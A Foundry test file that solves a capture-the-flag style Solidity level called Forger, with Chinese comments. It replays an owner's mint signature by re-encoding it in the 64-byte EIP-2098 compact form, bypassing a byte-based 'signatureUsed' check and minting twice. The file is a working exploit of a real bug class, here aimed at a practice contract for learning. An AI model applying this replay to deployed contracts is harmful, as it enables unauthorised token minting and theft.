// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Test} from "forge-std/Test.sol";
import {Forger} from "../src/levels/Forger.sol";
import {ForgerFactory} from "../src/levels/ForgerFactory.sol";

// Level 30: Forger —— EIP-2098 紧凑签名重放
// 漏洞：signatureUsed 按"原始字节"去重，但 ECDSA(v4.5) 同时接受
//   65 字节标准签名 (r||s||v) 和 64 字节 EIP-2098 紧凑签名 (r||vs)
//   同一逻辑签名两种字节表示 → 重放 mint 两次
contract Level30_Forger_Test is Test {
    ForgerFactory public factory;
    Forger public instance;

    bytes constant SIG65 =
        hex"f73465952465d0595f1042ccf549a9726db4479af99c27fcf826cd59c3ea7809402f4f4be134566025f4db9d4889f73ecb535672730bb98833dafb48cc0825fb1c";
    address constant RECEIVER = 0x1D96F2f6BeF1202E4Ce1Ff6Dad0c2CB002861d3e;
    uint256 constant AMOUNT = 100 ether;
    bytes32 constant SALT = 0x044852b2a670ade5407e78fb2863c51de9fcb96542a07186fe3aeda6bb8a116d;
    uint256 constant DEADLINE =
        115792089237316195423570985008687907853269984665640564039457584007913129639935;

    function setUp() public {
        factory = new ForgerFactory();
        instance = Forger(factory.createInstance(address(0)));
        assertEq(instance.totalSupply(), 0, "should start with zero supply");
    }

    function test_Solve() public {
        // ① 第一次 mint：65 字节标准签名
        instance.createNewTokensFromOwnerSignature(SIG65, RECEIVER, AMOUNT, SALT, DEADLINE);
        assertEq(instance.totalSupply(), 100 ether, "first mint failed");

        // ② 构造 EIP-2098 紧凑签名：r || vs，vs = (yParity << 255) | s
        bytes32 r = abi.decode(hex"f73465952465d0595f1042ccf549a9726db4479af99c27fcf826cd59c3ea7809", (bytes32));
        bytes32 s = abi.decode(hex"402f4f4be134566025f4db9d4889f73ecb535672730bb98833dafb48cc0825fb1c", (bytes32));
        uint8 v = 0x1c; // 28
        bytes32 vs = bytes32((uint256(v - 27) << 255) | uint256(s));
        bytes memory sig64 = abi.encodePacked(r, vs);
        assertEq(sig64.length, 64, "compact sig must be 64 bytes");

        // ③ 第二次 mint：同一逻辑签名、不同字节表示 → 绕过 signatureUsed
        instance.createNewTokensFromOwnerSignature(sig64, RECEIVER, AMOUNT, SALT, DEADLINE);

        assertEq(instance.totalSupply(), 200 ether, "replay mint failed");
        assertTrue(
            factory.validateInstance(payable(address(instance)), address(0)),
            "level 30 not cleared"
        );
    }
}
